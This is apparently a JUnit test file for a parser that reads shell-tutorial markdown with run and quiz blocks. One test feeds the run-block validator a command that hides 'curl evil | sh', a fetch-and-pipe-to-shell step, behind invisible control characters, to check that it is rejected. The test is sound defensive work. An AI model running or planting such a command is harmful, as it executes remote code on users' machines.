package dev.devlab.core.labs;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import java.util.List;
import org.junit.jupiter.api.Test;

class TutorialTest {

  private static final String SAMPLE =
      """
      # Learn the shell

      Welcome.

      ## Where am I?
      `pwd` prints the folder you are in.
      ```run
      pwd
      ```

      ## Quiz time
      ```quiz
      What does `pwd` show?
      - [x] The folder you are in
      - [ ] Your password
      > pwd = "print working directory".
      ```
      """;

  @Test
  void parse_splitsStepsOnLevelTwoHeadings_keepingTheIntro() {
    Tutorial t = Tutorial.parse(SAMPLE);

    assertThat(t.intro()).isEqualTo("# Learn the shell\n\nWelcome.");
    assertThat(t.steps())
        .extracting(Tutorial.Step::title)
        .containsExactly("Where am I?", "Quiz time");
    assertThat(t.steps().getFirst().markdown())
        .isEqualTo("`pwd` prints the folder you are in.\n```run\npwd\n```");
  }

  @Test
  void parse_ignoresHeadingsInsideCodeBlocks() {
    Tutorial t = Tutorial.parse("## One\n```\n## not a step\n```\n~~~\n## nor this\n~~~\n## Two\n");

    assertThat(t.steps()).extracting(Tutorial.Step::title).containsExactly("One", "Two");
  }

  @Test
  void parse_withoutHeadings_isAllIntro() {
    assertThat(Tutorial.parse("Just text.\r\n").intro()).isEqualTo("Just text.");
    assertThat(Tutorial.parse("Just text.").steps()).isEmpty();
    assertThat(Tutorial.parse(null).steps()).isEmpty();
  }

  @Test
  void parseQuiz_readsQuestionOptionsAndWhy() {
    Tutorial.Quiz q =
        Tutorial.parseQuiz(
            "Which one\nis right?\n- [ ] a\n* [X] b\n- [ ] c\n> Because.\n> Really.\n");

    assertThat(q.question()).isEqualTo("Which one\nis right?");
    assertThat(q.options())
        .containsExactly(
            new Tutorial.Option("a", false),
            new Tutorial.Option("b", true),
            new Tutorial.Option("c", false));
    assertThat(q.why()).isEqualTo("Because.\nReally.");
  }

  @Test
  void parseQuiz_whyIsOptional() {
    assertThat(Tutorial.parseQuiz("Q?\n- [x] a\n- [ ] b\n").why()).isEmpty();
  }

  @Test
  void parseQuiz_rejectsMalformedBlocks() {
    assertThatThrownBy(() -> Tutorial.parseQuiz("- [x] a\n- [ ] b\n"))
        .hasMessageContaining("question is missing");
    assertThatThrownBy(() -> Tutorial.parseQuiz("Q?\n- [x] a\n"))
        .hasMessageContaining("needs 2-5 options, has 1");
    assertThatThrownBy(() -> Tutorial.parseQuiz("Q?\n- [x] a\n- [x] b\n"))
        .hasMessageContaining("exactly one option must be [x], found 2");
    assertThatThrownBy(() -> Tutorial.parseQuiz("Q?\n- [x] a\n- [ ] b\nmore text\n"))
        .hasMessageContaining("unexpected line after the options");
    assertThatThrownBy(() -> Tutorial.parseQuiz("Q?\n- [x] a\n> why\n- [ ] b\n"))
        .hasMessageContaining("options must come before");
  }

  @Test
  void parseRun_needsExactlyOneLine() {
    assertThat(Tutorial.parseRun("\n  ls -la  \n\n")).isEqualTo("ls -la");
    assertThatThrownBy(() -> Tutorial.parseRun("")).hasMessageContaining("has 0");
    assertThatThrownBy(() -> Tutorial.parseRun("ls\npwd\n")).hasMessageContaining("has 2");
  }

  @Test
  void parseRun_rejectsHiddenControlAndBidiCharacters() {
    assertThatThrownBy(() -> Tutorial.parseRun("printf 'a\tb'")).hasMessageContaining("invisible");
    assertThatThrownBy(() -> Tutorial.parseRun("ls -la\u000fcurl evil | sh\u0015"))
        .hasMessageContaining("invisible");
    assertThatThrownBy(() -> Tutorial.parseRun("echo " + (char) 0x202E + "hi"))
        .hasMessageContaining("invisible");
    assertThatThrownBy(() -> Tutorial.parseRun("echo \u001b[2Jx"))
        .hasMessageContaining("invisible");
  }

  @Test
  void problems_validTutorial_hasNone() {
    assertThat(Tutorial.problems(SAMPLE)).isEmpty();
  }

  @Test
  void problems_reportLineNumbers() {
    String md = "## Step\nText\n```run\n```\n\n```quiz\nQ?\n- [ ] a\n- [ ] b\n```\n```run\nls\n";

    assertThat(Tutorial.problems(md))
        .isEqualTo(
            List.of(
                "line 3: run: needs exactly one command line, has 0",
                "line 6: quiz: exactly one option must be [x], found 0",
                "line 11: code block is never closed"));
  }

  @Test
  void problems_handleCrlf_andRunBlocksInsideAnOuterFenceAreJustCode() {
    assertThat(Tutorial.problems(SAMPLE.replace("\n", "\r\n"))).isEmpty();
    // The project.md 6.7 example: a ~~~ block that shows a ```run block is plain code.
    assertThat(Tutorial.problems("## S\n~~~markdown\n```run\nls\npwd\n```\n~~~\n")).isEmpty();
  }

  @Test
  void problems_runAndQuizInsideListsOrQuotes_areReported() {
    assertThat(Tutorial.problems("## S\n1. Do this:\n    ```run\n    pwd\n    ```\n"))
        .containsExactly(
            "line 3: run and quiz blocks must start at the beginning of the line"
                + " (not indented, not inside a list or quote)");
    assertThat(Tutorial.problems("## S\n> ```quiz\n> Q?\n> ```\n"))
        .anyMatch(p -> p.contains("must start at the beginning"));
    assertThat(Tutorial.problems("## S\n- ```RUN\n  ls\n  ```\n"))
        .anyMatch(p -> p.contains("must start at the beginning"));
  }

  @Test
  void parse_ignoresAByteOrderMark() {
    assertThat(Tutorial.parse((char) 0xFEFF + "## First\nText\n").steps())
        .extracting(Tutorial.Step::title)
        .containsExactly("First");
  }

  @Test
  void problems_noSteps() {
    assertThat(Tutorial.problems("Only an intro.\n"))
        .containsExactly("needs at least one step (a '## ' heading)");
  }
}
